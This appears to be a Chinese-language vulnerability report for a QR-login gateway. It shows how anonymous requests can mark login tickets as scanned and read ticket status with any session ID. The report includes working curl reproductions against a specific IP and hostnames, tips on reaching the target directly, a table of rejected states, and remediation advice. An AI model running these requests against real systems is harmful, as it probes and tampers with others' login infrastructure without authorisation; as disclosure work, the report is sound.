# uc-gateway 扫码登录票据状态可非预期写入（PATCH status=1）+ status_info 不校验 session_id

## 0. 定位
- 入口：`http://14.103.209.210/v1.1/qr_tickets/{ticket}`（Host: `uc-gateway.sdp.cn.ndhy.com`，80）
  同集群 HTTPS：`https://14.103.209.210` + Host `uc-gateway.cn.ndhy.com` + `-k` + `--resolve`
- 组件：Kong 3.11.0.2 Enterprise Edition 前置 → 上游 Java UC 网关（响应头 Pinpoint-TraceID 回吐 `uc-gateway-10.135.x.x` 实例名）
- 性质：App 端票据状态回写接口对 `status=1`（SCANNED）缺授权；轮询接口不校验 session_id 归属

## 1. 前置条件
1) 出口 IP 在 SDP 数据面准入名单（实测 VPS 134.122.169.32 可直连；普通公网出口常挂起无响应）。
2) **必须 `--noproxy '*'` 直连**；443 入口用 `--resolve <host>:443:14.103.209.210` 固定 IP 保住 SNI。
3) 请求头 `sdp-app-id` 非空即可（实测任意值均可；前端公开常量形如
   `b4fb92a0-af7f-49cb-b270-8f62afac1133`，是前端常量而不是凭据）。
4) 无需任何 Cookie / Token / Authorization。

## 2. 复现（bash / curl，2026-11-12 01:19–01:22 UTC 实测）

### 2.1 匿名签发票据（前置面）
```bash
curl -sS --noproxy '*' -D- -X POST 'http://14.103.209.210/v1.1/qr_tickets' \
  -H 'Host: uc-gateway.sdp.cn.ndhy.com' \
  -H 'sdp-app-id: b4fb92a0-af7f-49cb-b270-8f62afac1133' \
  -H 'Content-Length: 0'
```
期望：
```http
HTTP/1.1 200 OK
{"ticket":"2def9b4d-...","expire_at":1794446647240}
```
> 票据为 128bit 随机 UUID，不可枚举；签发面本身见知识库条目 `sdp-uc-gateway-public-users-anon-employee-directory-qr-ticke`（kb id=672），本条只聚焦状态回写。

### 2.2 基线读状态（session_id 随便填）
```bash
curl -sS --noproxy '*' \
  -H 'Host: uc-gateway.sdp.cn.ndhy.com' -H 'sdp-app-id: x' \
  'http://14.103.209.210/v1.1/qr_tickets/<TICKET>/sessions/00000000-0000-4000-8000-000000000000/status_info'
```
期望：`HTTP/1.1 200`，`{"status":0,"data":null}`
→ 随机 session_id 也 200，说明票据与会话没有绑定。

### 2.3 核心：匿名 PATCH status=1（SCANNED）
```bash
curl -sS --noproxy '*' -D- -X PATCH 'http://14.103.209.210/v1.1/qr_tickets/<TICKET>' \
  -H 'Host: uc-gateway.sdp.cn.ndhy.com' -H 'sdp-app-id: x' \
  -H 'Content-Type: application/json' \
  -d '{"status":1}'
```
期望：
```http
HTTP/1.1 200 OK
Content-Length: 0
```
无 Authorization 仍 200。

### 2.4 状态确被改写（换另一个随机 session_id）
```bash
curl -sS --noproxy '*' \
  -H 'Host: uc-gateway.sdp.cn.ndhy.com' -H 'sdp-app-id: x' \
  'http://14.103.209.210/v1.1/qr_tickets/<TICKET>/sessions/11111111-1111-4111-8111-111111111111/status_info'
```
期望：`HTTP/1.1 200`，`{"status":1,"data":{"account_id":0,"user_id":0}}`

### 2.5 身份字段注入尝试（被服务端忽略）
```bash
-d '{"status":1,"account_id":5,"user_id":5,"nick_name":"XXX","access_token":"yyy"}'
```
PATCH 仍 200，但 status_info 的 data 仍为 `{"account_id":0,"user_id":0}` → 不能伪造身份。

## 3. 边界（实测封口，务必带上，否则会误判为会话接管）
| 请求 | 结果 |
|---|---|
| `{"status":0}` 重置已扫票据 | `401 {"code":"UC/UNAUTHORIZED","message":"无权限"}` |
| `{"status":2}` / `"2"` / `2.0` / `{"status":2,"data":{}}` | 401 UC/UNAUTHORIZED |
| `{"status":3}` / `{"status":4}` / `{"status":5}` | 401 UC/UNAUTHORIZED |
| `{"status":9}` | `400`（非法状态） |
| 伪造/不存在 ticket 调 status_info | `400 {"code":"UC/INVALID_TICKET","message":"无效的ticket"}` |
| 自建 person 账号持 token 打 status=2 | 同样 401（不是"匿名特例"） |

兑换/登录端点枚举全 404 `WAF/URI_NOT_FOUND`（无处理器）：
`/v1.1/qr_tickets/{t}/token`、`/login`、`/exchange`、`/result`、`/sessions/{sid}`、
`/sessions/{sid}/{login,token,exchange,confirm,result}`、`/v1.1/qr_login/{t}`，
以及 `GET/POST /v1.1/qr_tickets/{t}/sessions`。

`status_info` 在可达状态只回 `account_id=0` / `user_id=0`，从不回吐 `access_token` / `nick_name` / 真实 `user_id`。

## 4. 判据与证伪
- 成立：匿名（无 Authorization）`PATCH {"status":1}` → 200（Content-Length: 0），且随后 `status_info` 从 `"status":0` 变为 `"status":1`；任意随机 `session_id` 均返回 200。
- 证伪：匿名 PATCH status=1 返回 401/403；或 PATCH 后 status_info 仍为 status=0；或 status_info 拒绝非创建方 session_id。
- 影响定级：仅 status=1 可匿名写、无法推进到 AGREE/SUCCESS、换不出 token → **low**（登录流程状态机缺授权 + 票据与会话解绑）。
- 不满足服务端权限 / 后台权限 / 数据库读写 / 资金级 / 同源 JS 注入任一项。

## 5. 失败时的常见原因
- 0 字节 / 超时：出口 IP 未被 SDP 准入，或流量走了企业/平台 CONNECT 代理（必须 `--noproxy '*'`）。
- 443 TLS 报错：缺 `-k`，或只改 Host 头没做 `--resolve`（SNI 落地到默认站点）。
- `103B {"message":"no Route matched"}`：该 Host 未在 Kong 配置，别判成全网放行。
- `401 UC/UNAUTHORIZED`：status 不是 1（其余状态本来就要授权），或 `sdp-app-id` 为空。
- `400 UC/INVALID_TICKET`：ticket 拼错或已过期（票据 expire_at 是毫秒时间戳）。

## 6. 修复建议
1) `PATCH /v1.1/qr_tickets/{ticket}` 的 `status=1` 分支强制校验 App 登录态，并把状态回写绑定到扫码发起者身份。
2) `GET .../status_info` 强校验 `session_id` 必须为该票据创建时的合法会话，否则 401/404。
3) 状态机对 status 增加归属校验与幂等约束（SCANNED → AGREE/REJECT 仅同一认证主体可推进）。
4) 若产品设计要求「扫一扫」事件匿名上报，至少对 ticket+client 做防重放/频率限制，且 SCANNED 状态不回吐任何账号字段。
